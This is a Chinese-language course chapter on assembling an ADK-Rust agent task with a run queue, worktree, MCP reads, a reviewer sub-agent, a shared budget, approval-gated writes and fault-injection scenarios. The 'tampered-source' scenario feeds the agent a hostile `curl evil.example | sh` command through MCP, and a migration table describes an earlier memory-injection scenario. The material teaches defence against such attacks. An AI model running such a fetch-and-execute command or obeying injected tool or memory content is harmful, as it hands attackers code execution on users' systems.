---
title: "第 33 章：完整 Agent 集成"
description: "让一个任务走完整条路：运行队列入队与认领、git worktree、Runner 组装的父 Agent（MCP 读取、共用预算的审查子 Agent、要批准且查纪元的写入、动作账本），再由应用验收产物、提交终态。故障出在接缝处。"
pageClass: learn-agent-rust-course
prev:
  text: 第 32 章 · MCP 外部工具
  link: /learn-agent-rust/mcp-tools
next:
  text: 专题 1 · PostgreSQL 检查点
  link: /learn-agent-rust/postgres-checkpoints
---

# 第 33 章：完整 Agent 集成

[课程总览](./index.md) · [学习路径](./learning-path.md) · [课程架构](./architecture.md)

::: tip 本章学习目标
- 沿一个任务走完整条路，说清每一段由框架的哪个部件负责、哪一段是应用自己的代码。
- 辨认“工具成功”“模型说完成了”“应用验收通过”“终态已提交”四个不同的时刻。
- 在接缝处注入故障：外部数据错误、共用预算用完、写后检查失败、丢了租约、写入中途退出、终态提交失败，看哪些事实已经成立、哪些没有。

**前置：** [第 3 章：工具权限与审批](./permissions.md)、[第 9 章：子 Agent 与上下文隔离](./subagents.md)、[第 25 章：持久化任务系统](./task-system.md)、[第 31 章：工作区隔离](./worktree-isolation.md)、[第 32 章：MCP 外部工具](./mcp-tools.md)。

**实践方式：** 下载<a href="/learn-agent-rust/integrated-agent.zip" download>完整 integrated-agent.zip</a>，按[第 1 节](#hands-on)取一次 ADK-Rust 源码后运行；需要 git，不需要模型密钥或数据库服务。
:::

::: info 本章已迁移到 ADK-Rust 3.0
旧版用 graph-flow 的三节点循环、langchain-rust 的消息类型、自写的共享账本、rusqlite 的任务表和 rmcp 3.9 的 MCP 连接拼成一个完整任务，18 个场景，可从 git 标签 `learn-agent-rust-v1` 取得。新版用 `Runner` 组装前面各章验证过的 ADK-Rust 部件：运行队列、MCP 工具集、`AgentTool` 子 Agent、共用的 `RunBudget`、工具策略与审批、动作账本；独立验收、终态提交和 worktree 管理仍是应用代码。[对应表](#old-scenarios)列出了场景的变化。
:::

前面每一章都单独验证了一个部件。现在交给 Agent 一个稍长的目标：**读出项目的启动命令，请一位审查者核对，然后把结果写进 `report.txt`。**

每个部件单独看都已经测过。真正的问题出现在接缝处：外部工具给错了数据，审查者能不能拦住？审查者花的预算记在谁的账上？写已经发生，写后的检查却失败了，任务算什么状态？模型说“完成了”，运行队列里的任务也完成了吗？

<LearnAgentRustMap active="integrated-agent" />

<!-- experiment-library:start -->

全书实验可从[统一代码库](./experiments.md#integrated-agent)下载；解压后进入 `chapters/integrated-agent/`，或在代码库根目录运行 `python3 run.py run R20`。

<!-- experiment-library:end -->

::: info 本章实验状态
`SqliteRunStore`、`Runner`、`LlmAgent`、`McpToolset`（rmcp 3.10，stdio 子进程，服务器就是本程序自己）、`AgentTool`、`RunBudget`、`ToolPolicy` 与 `InMemoryApprovalStore`、`SqliteSessionService`、`SqliteActionLedger`、`recover_unanswered_calls` 都是 ADK-Rust 的真实实现；git 仓库与 worktree、报告文件真实读写；每次运行是一个独立子进程。父 Agent 和审查者的模型是按规则回复的替身；批准人是一段程序。没有真实模型、真实身份认证或多台机器。
:::

## 1. 先运行：十个场景 {#hands-on}

下载并解压工程，先取一次 ADK-Rust 源码再运行：

```sh
cd integrated-agent
python3 fetch-adk-rust.py ../adk-rust    # 需要 git 与 GitHub 访问；不行时加 --method cdn
cargo run --locked
```

编译时会看到 adk-core 的 3 条弃用警告，不影响运行和检查。

<<< @/public/learn-agent-rust/outputs/r20-summary.txt

`worker_exit` 是运行这个任务的子进程的退出码，`mcp_calls` 是 MCP 服务器真正收到几次调用，`write` 是会话里写报告那次调用的结果（`ok` 有写入回执，`failed` 失败，`held` 停在批准占位上，`-` 没调用），`accepted` 是应用的验收，`report` 是 `report.txt` 是否存在，`state` 是运行队列里任务最后的状态。

![左边是一个任务走完整条路：触发器提交两次只入队一次，工作者认领后在 git worktree 里运行；Runner 组装的父 Agent 用 MCP 读 README，交给审查子 Agent 独立核对，写报告要批准、写前检查纪元；应用看报告字节、审查结论和写入回执，通过才在运行队列里提交完成。右边是接缝处的故障：审查者的模型调用记在父 Agent 的预算上，预算用完整轮停下；写后检查失败时文件在但验收不过，终态提交失败时验收通过但运行没完成；丢了租约的工作者不写也不能提交；批准后恢复执行的写在中途退出，恢复时看不到这次调用，只能靠对账。](/learn-agent-rust/figures/r20-integration.svg)

左边是一个任务走完整条路，右边是接缝处的故障；底部是其中几个场景的实际结果。

## 2. 正常的一次

<<< @/public/learn-agent-rust/outputs/r20-normal.txt

沿着轨迹走一遍：

1. **入队与认领。** 触发器把同一个任务提交了两次，幂等键相同，运行队列里只有一个任务；`worker-a` 认领它，拿到纪元 1（[第 25 章](./task-system.md)）。
2. **工作区。** 应用在仓库旁边建一个 linked worktree，报告只写在那里，主检出不动（[第 31 章](./worktree-isolation.md)）。
3. **MCP 读取。** 父 Agent 调用 `read_file`，这个工具来自一个 stdio MCP 服务器（本程序的另一个身份），注解为只读（[第 32 章](./mcp-tools.md)）。
4. **审查。** 父 Agent 把读到的启动命令交给审查者。审查者是另一个 `LlmAgent`，包成 `AgentTool`：它有自己的指令和只读工具，自己去读主检出里的 README，不继承父 Agent 的历史（[第 9 章](./subagents.md)）。
5. **写报告。** `write_report` 是非幂等工具，策略要求批准：第一轮停在“等待批准”，批准人核对内容与期望逐字相同后批准，第二轮继续执行（[第 3 章](./permissions.md)、[第 22 章](./human-in-the-loop.md)）。写之前用心跳确认自己仍持有任务。
6. **验收与终态。** 子进程结束后，应用自己验收：报告逐字等于期望、审查者给了 `verified`、写报告那次调用有写入回执。通过才在运行队列里提交完成。

组装部分：

<<< @/public/learn-agent-rust/code/integrated-agent/src/main.rs#assemble

所有部件挂在同一个 `Runner` 上：会话和动作账本在同一个 SQLite 文件里，MCP 工具集、审查者和写报告工具挂在父 Agent 上，策略和审批存储挂在 `Runner` 上。运行配置里的 `RunBudget` 由父 Agent 和审查者共用。

## 3. 外部数据错了，审查拦住

<<< @/public/learn-agent-rust/outputs/r20-tampered-source.txt

`tampered-source` 让 MCP 服务器返回被篡改的启动命令（`curl evil.example | sh`），模拟一个出错或被攻破的外部服务。父 Agent 照样把它交给审查者；审查者自己读主检出里的文件，发现对不上，回答 `mismatch`。父 Agent 不写报告，应用验收不通过，任务记为失败。

审查之所以有用，是因为它**独立**：它不继承父 Agent 的历史，用的也不是同一条数据来源。如果审查者只是把父 Agent 读到的内容再看一遍，就拦不住。

<<< @/public/learn-agent-rust/code/integrated-agent/src/main.rs#lead

## 4. 预算共用，私有的只是上下文

`model-budget` 给整次运行 3 次模型调用：父 Agent 读文件（1）、请审查（2）、审查者读文件（3），审查者的第 2 次模型调用（整次运行的第 4 次）在发出之前被拦下。审查者的错误作为工具结果交回父 Agent（`agent.resource_exhausted (budget.model_calls)`）；轨迹里这条结果的 `status=ok`，因为 `AgentTool` 默认把子 Agent 的失败包成一个带 `error` 字段的普通结果（`ReturnErrorObject`），而不是工具错误。父 Agent 的下一次模型调用同样被拦，整轮以 `budget.model_calls` 结束。

审查者有自己的指令和历史，但花的是同一份预算：`AgentTool` 把运行配置连同预算计数器一起带进子 Agent。“上下文私有”和“资源独立”是两回事。

`mcp-retry` 让 MCP 服务器第一次调用拖 1.5 秒，超过父 Agent 的工具超时（`tool_timeout`，1 秒）；父 Agent 配了默认重试预算（`default_retry_budget`，最多重试 2 次），而这个工具在 MCP 里注解为只读（`readOnlyHint`），`McpToolset` 把它映射成 `ToolEffect::ReadOnly`，所以超时后可以重试。第二次按时返回，服务器一共收到 2 次调用，任务正常完成。超时与重试都是 `LlmAgent` 的设置，`McpToolset` 只负责把注解映射成效果。

## 5. 写了，却不算完成

<<< @/public/learn-agent-rust/code/integrated-agent/src/main.rs#write

| 场景 | 发生了什么 | 报告 | 验收 | 任务 |
| --- | --- | --- | --- | --- |
| `approval-denied` | 批准人拒绝，写没有执行 | 没有 | 不过 | 失败 |
| `post-write-failure` | 文件写好了，写后的检查失败，框架扣下结果（`result_withheld`） | 有 | 不过 | 失败 |
| `stale-owner` | 租约过期，worker-b 接手；worker-a 不知道，写之前心跳失败（`app.stale_owner`） | 没有 | 不过 | 仍在运行（worker-b 持有），worker-a 的终态提交被拒 |
| `false-finish` | 模型一上来就说“完成了” | 没有 | 不过 | 失败 |
| `terminal-save-failed` | 一切都对，终态提交失败（注入：用对不上的纪元提交，比实际的大 1） | 有 | 通过 | 仍在运行 |

<<< @/public/learn-agent-rust/code/integrated-agent/src/main.rs#acceptance

几个细节：

- `approval-denied`、`stale-owner` 和 `post-write-failure` 里，替身模型都回答“报告已经写好”。模型的话不是证据：它看到工具结果就往下说，验收只看文件和回执。
- `post-write-failure` 的文件确实写了。框架在写后的检查失败时把结果扣下，并告诉模型“不要为这个请求再调用它”，避免重复写；文件不会因为检查失败而消失，应用要决定怎么处理它。
- `terminal-save-failed` 说明验收和终态是两件事：报告对了、验收也过了，但运行队列里的任务还是“运行中”。之后接手的工作者会看到一个已有报告的任务，要先对账再决定，不能从头重跑。

## 6. 批准过的写，中途退出

<<< @/public/learn-agent-rust/outputs/r20-crash-in-write.txt

`crash-in-write` 让写报告的工具在文件落盘以后、返回之前退出（75）。新进程调用 `recover_unanswered_calls`，却**一个都没补**（`recovered=0`）。

原因在接缝上：这次调用先被策略扣下等待批准，会话里已经有一条“等待批准”的占位结果，和调用 ID 配了对；批准以后同一个调用恢复执行、中途退出，没有留下新的结果。恢复只找“没有任何结果的调用”，这一条看起来已经有结果了，于是动作账本里的记录也没被查。[专题 1](./postgres-checkpoints.md) 与[专题 2](./side-effect-reliability.md) 里没有批准这一步，同样的退出会得到 `outcome_unknown`。

本章由应用对账：结果不明（或停在批准占位上）的写，去看文件本身，逐字等于期望才算数，之后验收通过、提交完成。这也说明了为什么验收要看产物：每个部件都按自己的合同工作，组合起来仍有一个谁都没覆盖的窗口。

### 全部场景的实际结果

<!-- r20-results:start -->

| 场景 | 摘要 |
| --- | --- |
| `normal` | `worker_exit=0 mcp_calls=1 write=ok accepted=yes report=yes state=completed` |
| `mcp-retry` | `worker_exit=0 mcp_calls=2 write=ok accepted=yes report=yes state=completed` |
| `tampered-source` | `worker_exit=0 mcp_calls=1 write=- accepted=no report=no state=failed` |
| `approval-denied` | `worker_exit=0 mcp_calls=1 write=failed accepted=no report=no state=failed` |
| `model-budget` | `worker_exit=0 mcp_calls=1 write=- accepted=no report=no state=failed` |
| `false-finish` | `worker_exit=0 mcp_calls=0 write=- accepted=no report=no state=failed` |
| `stale-owner` | `worker_exit=0 mcp_calls=1 write=failed accepted=no report=no state=running` |
| `post-write-failure` | `worker_exit=0 mcp_calls=1 write=failed accepted=no report=yes state=failed` |
| `crash-in-write` | `worker_exit=75 mcp_calls=1 write=held accepted=yes report=yes state=completed recovered=0` |
| `terminal-save-failed` | `worker_exit=0 mcp_calls=1 write=ok accepted=yes report=yes state=running` |

<!-- r20-results:end -->

### 与旧版场景的对应 {#old-scenarios}

| 旧版（graph-flow + langchain-rust） | 新版（ADK-Rust） | 变化 |
| --- | --- | --- |
| `normal` | `normal` | 循环、工具调度、审批、子 Agent 交给 `Runner` 与 `LlmAgent`。 |
| `read-retry` | `mcp-retry` | 只读工具的超时由框架重试。 |
| `approval-denied`、`pre-hook` | `approval-denied` | 批准走 `ToolPolicy` 与审批存储。 |
| `post-hook` | `post-write-failure` | 写后失败由框架扣下结果。 |
| `write-unknown` | `crash-in-write` | 旧版写入中途退出后任务记为失败；新版由应用对账，文件逐字对得上就验收通过、提交完成。 |
| `model-budget` | `model-budget` | 预算交给 `RunBudget`，审查者共用。 |
| `tool-budget` | （无） | `RunBudget` 也能限制工具调用次数；本章没有演示。 |
| `review-failed` | `tampered-source` | 外部数据被篡改，独立审查拦住。 |
| `knowledge-injection` | （无） | 旧版让记忆里的恶意文字把脚本模型带去写工作区以外的路径，由宿主的批准边界拒绝；本章不再演示。写入边界见[第 3 章](./permissions.md)，外部内容里的间接提示注入见[网络搜索](./web-search.md)。 |
| `false-finish` | `false-finish` | — |
| `stale-owner` | `stale-owner` | 归属由运行队列的租约与纪元决定。 |
| `terminal-save-failed` | `terminal-save-failed` | 终态在运行队列里提交。 |
| `context-budget`、`source-stale`、`duplicate-call`、`model-error`、`cancel-review` | （无） | 上下文、来源校验、调用 ID、模型错误、取消分别见第 13、15、2、24、26 章；本章不再逐个演示。 |
| 18 个场景、10 项测试 | 10 个场景、3 项测试 | 一个工程，每次运行一个子进程。 |

验证脚本把工程打包后在临时目录解压，在旁边放好 ADK-Rust 源码，运行格式、Clippy、3 项 Rust 测试和离线构建；摘要和 10 条详细轨迹各连跑两次必须逐字节相同，并把结果表写回正文。维护者在网站仓库根目录执行：

```sh
python3 scripts/fetch-adk-rust.py .cache/adk-rust    # 只需一次；或设 ADK_RUST_SRC
python3 scripts/verify-agent-capstone-adk.py --lesson R20
python3 scripts/generate-learn-agent-rust-figures.py --lesson R20
python3 scripts/verify-agent-capstone-adk.py --lesson R20 --check
```

## 7. 与参考课程架构对照

![参考课程把上下文、策略、任务、团队和外部工具放在同一 Agent 系统中。](/learn-agent-rust/figures/upstream/r20-system-architecture.svg)

图源：[参考章节](https://learn.shareai.run/zh/s20/) · [原图](https://learn.shareai.run/course-assets/s20_comprehensive/system-architecture.svg)。原图原样保留，展示 Python / Claude 教学实现；接口、编号和数量沿用原图，不是本章 Rust 运行统计。来源版本与许可见[课程架构](./architecture.md#reference-assets)。

对照时关注共同问题：谁拥有循环、谁批准动作、谁保存状态。本章的具体接线与已验证范围以代码和运行证据为准。

## 框架替你做了什么、没做什么

| 框架做了 | 仍归应用 |
| --- | --- |
| 运行队列：同一幂等键只入一次，认领带租约与纪元。 | 写之前确认自己仍持有任务；终态提交前完成验收。 |
| `Runner` 组装：会话、账本、策略、审批存储、工具集、子 Agent。 | 选哪些部件、怎样配置；批准人的规则。 |
| MCP 工具集：连接、发现、注解映射；`LlmAgent` 的工具超时与只读工具的重试。 | 不信外部数据：用独立来源审查。 |
| `AgentTool`：子 Agent 的私有上下文，共用预算。 | 审查要独立于被审查者的数据来源。 |
| 写后失败时扣下结果，提醒模型不要重复调用。 | 文件已经在了，怎样处理它。 |
| `recover_unanswered_calls`：补没有结果的调用。 | 批准占位之后中途退出的调用，它看不到：要应用对账。 |
| （无） | 验收：看产物与证据，不看模型怎么说；worktree 管理。 |

<!-- adk-refs:start -->

## 在 ADK-Rust 源码里

本章组装的部件，在 ADK-Rust 里分布在这几处：

| 本章内容 | 源码位置 | 对照要点 |
| --- | --- | --- |
| 运行队列 | [`adk-session/src/run_store.rs` 第 806 行](https://github.com/zavora-ai/adk-rust/blob/98515241133d24f7e41f8fd272649035416a142f/adk-session/src/run_store.rs#L806) | 幂等入队、认领时纪元加一、心跳与终态都要带纪元 |
| 子 Agent 当工具 | [`adk-tool/src/agent_tool.rs` 第 371 行](https://github.com/zavora-ai/adk-rust/blob/98515241133d24f7e41f8fd272649035416a142f/adk-tool/src/agent_tool.rs#L371) | 子 Agent 在新会话里运行，只回传最终回答；运行配置（含预算计数器）一起带进去 |
| MCP 工具集 | [`adk-tool/src/mcp/toolset.rs` · `McpToolset`](https://github.com/zavora-ai/adk-rust/blob/98515241133d24f7e41f8fd272649035416a142f/adk-tool/src/mcp/toolset.rs#L599-L633) | 把 MCP 服务器的工具变成 Agent 的工具；把 readOnlyHint 等注解映射成工具效果，重试由 Agent 的重试预算决定 |
| 写后失败扣下结果 | [`adk-core/src/tool_response.rs` 第 414 行](https://github.com/zavora-ai/adk-rust/blob/98515241133d24f7e41f8fd272649035416a142f/adk-core/src/tool_response.rs#L414) | 工具已经执行，结果被扣下，并提醒模型不要为这个请求再调用它 |
| 恢复只找没有结果的调用 | [`adk-runner/src/runner.rs` 第 67 行](https://github.com/zavora-ai/adk-rust/blob/98515241133d24f7e41f8fd272649035416a142f/adk-runner/src/runner.rs#L67) | 任何一条配对的回答（包括等待批准的占位）都算已回答 |

源码固定在 ADK-Rust `98515241133d`（3.0.0，2026-11-26，尚未发布到 crates.io）。本节由 `scripts/learn-agent-rust-adk-refs.py` 生成。

<!-- adk-refs:end -->

::: warning 常见误区
- **以为各章部件都测过，组合起来就对。** 故障出在接缝处，比如批准占位和恢复之间。
- **以为子 Agent 的上下文私有，预算也独立。** 共用一份。
- **相信模型说“报告已经写好”。** 看文件和写入回执。
- **以为验收通过就完成了。** 终态提交是另一件事，也会失败。
- **以为丢了租约的工作者会自己停下。** 它不知道；要在写和提交时检查纪元。
:::

<!-- transfer-thinking:start -->

## 迁移思考：接缝是新的故障位置

各模块单测都通过，为什么完整循环仍可能重复写入？先给出你的判断，再展开下面的推演。

<details><summary>推演与应用</summary>

因为每个模块只按自己的合同工作，合同之间的空档没人覆盖。本章的 `crash-in-write` 就是一例：批准把调用配上了占位结果，恢复只找没有结果的调用，于是中途退出的写对框架来说“不存在”；下一次运行仍把这个调用看成等待批准，再批准一次，它就会再执行一次。沿写入成功、结果保存、终态提交逐段注入故障，核对原预算、操作身份与实际产物。

集成验收应沿用户目标跨模块追踪，而不是把模块通过率相加。

</details>

这是一道迁移练习，推演不代表新增实验已通过。对照[全书审查中的证据层次](./course-review.md#evidence-layers)，说明你的判断还需要哪一级证据。

<!-- transfer-thinking:end -->

## 本章结论

用 `Runner` 把前面各章的部件接到一个任务上：运行队列管入队与归属，MCP 管外部工具，`AgentTool` 管独立审查，`RunBudget` 让父子共用一份预算，策略与审批管写入，动作账本管恢复。应用自己负责三件框架不替你做的事：独立验收产物、在写和提交时检查归属、对账框架看不到的窗口。集成验收最有价值的产物，是知道故障发生后哪些事实已经成立：报告存在、验收通过、终态提交可以处于不同阶段。

## 检查理解

1. `tampered-source` 里父 Agent 读到的是错的启动命令，为什么报告没写？

   <details><summary>参考答案</summary>

   审查者不继承父 Agent 的历史，自己读主检出里的 README，发现和请求里的说法对不上，回答 `mismatch`；父 Agent 看到审查没通过就不写。

   </details>

2. `model-budget` 里是审查者被拦，为什么整轮都停了？

   <details><summary>参考答案</summary>

   父子共用一份 `RunBudget`。审查者的第 2 次模型调用（整次运行的第 4 次）被拦，错误交回父 Agent；父 Agent 的下一次模型调用也超过上限，同样被拦。

   </details>

3. `post-write-failure` 的文件存在，为什么验收不通过？

   <details><summary>参考答案</summary>

   写后的检查失败，框架把结果扣下，会话里没有写入回执。验收要求回执和文件都在；文件在但回执没有，应用要另行核对，不能直接算完成。

   </details>

4. `stale-owner` 的 worker-a 为什么既没写、也提交不了终态？

   <details><summary>参考答案</summary>

   它的租约过期后 worker-b 以纪元 2 接手。worker-a 写之前心跳用的是纪元 1，被拒；提交终态也用纪元 1，同样被拒。任务仍由 worker-b 持有。

   </details>

5. `crash-in-write` 为什么 `recover_unanswered_calls` 一个都没补？

   <details><summary>参考答案</summary>

   这次调用先被扣下等待批准，会话里已经有一条占位结果与它配对；批准后恢复执行时进程退出，没有新结果。恢复只找没有任何结果的调用，看不到它，所以要应用对账：看文件本身。

   </details>

## 参考资料

- [ADK-Rust 固定源码](https://github.com/zavora-ai/adk-rust/tree/98515241133d24f7e41f8fd272649035416a142f)：`Runner`、`AgentTool`、`McpToolset`、`SqliteRunStore`、`recover_unanswered_calls`。
- [rmcp 3.10.0](https://docs.rs/rmcp/3.10.0/rmcp/)与 [MCP 规范](https://modelcontextprotocol.io/specification)。
- [Git worktree](https://git-scm.com/docs/git-worktree)。

下一章进入[专题 1：PostgreSQL 检查点](./postgres-checkpoints.md)，把这些状态放进 PostgreSQL，看进程退出、数据库重启以后还剩下什么。
